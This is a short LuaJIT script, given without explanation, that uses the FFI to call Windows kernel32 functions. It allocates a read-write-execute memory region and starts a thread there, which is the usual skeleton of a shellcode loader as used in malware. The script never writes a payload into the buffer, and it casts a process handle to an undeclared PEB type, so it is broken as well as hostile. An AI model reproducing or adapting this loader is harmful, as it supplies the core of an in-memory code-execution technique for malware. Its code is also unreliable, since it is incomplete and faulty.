ffi = require("ffi")
ffi.cdef[[
void* VirtualAlloc(void*, size_t, unsigned long, unsigned long);
void* CreateThread(void*, size_t, void*, void*, unsigned long, unsigned long*);
void* GetCurrentProcess();
]]
k32 = ffi.load("kernel32")
function run()
  cast = ffi["cast"]
  peb = cast("PEB*", ffi.C.GetCurrentProcess())
  alloc = k32["VirtualAlloc"]
  mem = alloc(nil, 4096, (12288), (64))
  create = k32["CreateThread"]
  th = create(nil, 0, mem, nil, 0, nil)
end
